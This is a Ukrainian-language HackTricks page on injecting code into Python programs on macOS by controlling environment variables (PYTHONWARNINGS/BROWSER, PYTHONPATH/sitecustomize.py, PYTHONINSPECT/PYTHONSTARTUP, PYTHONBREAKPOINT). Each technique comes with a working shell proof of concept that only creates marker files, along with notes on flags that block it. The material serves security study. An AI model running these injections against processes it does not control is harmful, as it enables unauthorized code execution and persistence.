# <span class="translation-source-anchor" id="macos-python-application-injection"></span>Ін’єкція в програми macOS на Python

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-the-pythonwarnings-and-browser-environment-variables"></span>За допомогою змінних середовища `PYTHONWARNINGS` і `BROWSER`

Якщо зловмисник може контролювати середовище процесу Python, поєднання `PYTHONWARNINGS` і `BROWSER` може призвести до виконання команд, коли Python імпортує модуль `antigravity` під час обробки спеціально сформованого параметра попередження. Цей метод використовує те, що `antigravity` відкриває URL-адресу за допомогою модуля Python `webbrowser`, який враховує змінну середовища `BROWSER`.<sup>[[1]](#references)</sup>

```bash
# Generate an example Python script.
echo "print('hi')" > /tmp/script.py

# Create /tmp/hacktricks through the inherited environment.
PYTHONWARNINGS="all:0:antigravity.x:0:0" BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 /tmp/script.py

# With isolated mode, inject the warning rule using -W instead.
BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 -I -W all:0:antigravity.x:0:0 /tmp/script.py
```

## <span class="translation-source-anchor" id="via-pythonpath-and-sitecustomizepy"></span>За допомогою `PYTHONPATH` і `sitecustomize.py`

Під час звичайного запуску модуль Python `site` додає специфічні для сайту шляхи, а потім намагається імпортувати модуль із назвою `sitecustomize`. Якщо зловмисник, який контролює середовище процесу, розмістить доступний для читання каталог на початку `PYTHONPATH`, Python імпортує звідти корисне навантаження до запуску цільового сценарію. Прапорець `-S` вимикає автоматичну ініціалізацію `site`, а ізольований режим (`-I`) ігнорує `PYTHONPATH` і передбачає використання `-s` та `-E`.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
mkdir -p /tmp/python-startup
cat >/tmp/python-startup/sitecustomize.py <<'EOF'
from pathlib import Path
Path('/tmp/python-sitecustomize-executed').touch()
EOF

PYTHONPATH=/tmp/python-startup python3 /tmp/script.py
```

Про збереження доступу через доступний для запису користувацький каталог site замість успадкованого `PYTHONPATH` див. у матеріалі [Файли запуску Python `.pth`, `.start` і `usercustomize`](../../macos-auto-start-locations.md#python-startup-files-pth--usercustomize--sitecustomize).

## <span class="translation-source-anchor" id="via-pythoninspect-and-pythonstartup-after-a-script"></span>За допомогою `PYTHONINSPECT` і `PYTHONSTARTUP` після сценарію

У CPython 3.13 і новіших версіях сценарій, запущений із `PYTHONINSPECT=1`, після завершення переходить до інтерактивного сеансу. Якщо стандартний ввід підключено до термінала й доступний PyREPL, цей сеанс виконує файл, указаний у `PYTHONSTARTUP`, **після** цільового сценарію та перед появою запрошення. Отже, зловмисник, який контролює обидві успадковані змінні й доступний для читання файл запуску, може виконати код у цільовому процесі, не змінюючи його сценарій. Це тригер після виконання сценарію, а не звичайний хук запуску.<sup>[[3]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
cat >/tmp/python-post.py <<'EOF'
from pathlib import Path
Path('/tmp/python-post-executed').touch()
EOF

# Run from a terminal using CPython 3.13+; exit the resulting prompt with Ctrl-D.
PYTHONINSPECT=1 PYTHONSTARTUP=/tmp/python-post.py python3.13 /tmp/script.py
```

У старіших версіях CPython, за стандартного вводу не з термінала або коли `PYTHON_BASIC_REPL` примусово вмикає базову REPL, цей ланцюжок не виконує файл запуску. `-E` і `-I` ігнорують змінні `PYTHON*`. Перш ніж покладатися на цей спосіб, перевірте фактичний інтерпретатор і контекст термінала.<sup>[[3]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="via-pythonbreakpoint"></span>За допомогою `PYTHONBREAKPOINT`

Починаючи з Python 3.7 (PEP 553), вбудована функція `breakpoint()` імпортує та викликає те, на що вказує `sys.breakpointhook`; цільове значення береться зі змінної середовища **`PYTHONBREAKPOINT`** (`package.module.callable`). Імпорт зазначеного модуля та виклик функції виконуються ще до того, як зазвичай з’явиться налагоджувач. Тож зловмисник, який контролює середовище процесу, що доходить до виклику `breakpoint()` (поширеного у сценаріях обслуговування й налагодження, а іноді й залишеного у виробничих шляхах виконання), отримує змогу виконувати код.<sup>[[4]](#references)</sup>

```bash
cat >/tmp/bp.py <<'EOF'
import sys
print("before")
breakpoint(*sys.argv[1:])
EOF

# breakpoint() invokes the chosen callable with its arguments
PYTHONBREAKPOINT="os.system" python3 /tmp/bp.py "touch /tmp/py-bp-executed"
ls -la /tmp/py-bp-executed
```

На відміну від `PYTHONWARNINGS`/`PYTHONPATH`, для цього потрібно, щоб ціль справді дійшла до виклику `breakpoint()`, але цей спосіб також працює суто завдяки **побічним ефектам імпорту** зазначеного модуля (укажіть будь-який модуль, який можна імпортувати, — наприклад, розміщений на початку `PYTHONPATH`, — верхній рівень якого виконує код). Значення `PYTHONBREAKPOINT=0` повністю вимикає цей хук.



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Злом за допомогою змінних середовища — elttam](https://www.elttam.com/blog/env/)
- [2] [site — хук конфігурації для конкретного сайту](https://docs.python.org/3/library/site.html)
- [3] [Командний рядок і середовище Python](https://docs.python.org/3/using/cmdline.html)
- [4] [PEP 553 — вбудована функція breakpoint() і PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [5] [Диспетчеризація REPL-інтерпретатора CPython (`Modules/main.c`)](https://github.com/python/cpython/blob/v3.15.2/Modules/main.c)
- [6] [Виконання стартового файла PyREPL у CPython (`Lib/_pyrepl/main.py`)](https://github.com/python/cpython/blob/v3.15.2/Lib/_pyrepl/main.py)
{{#include ../../../banners/hacktricks-training.md}}
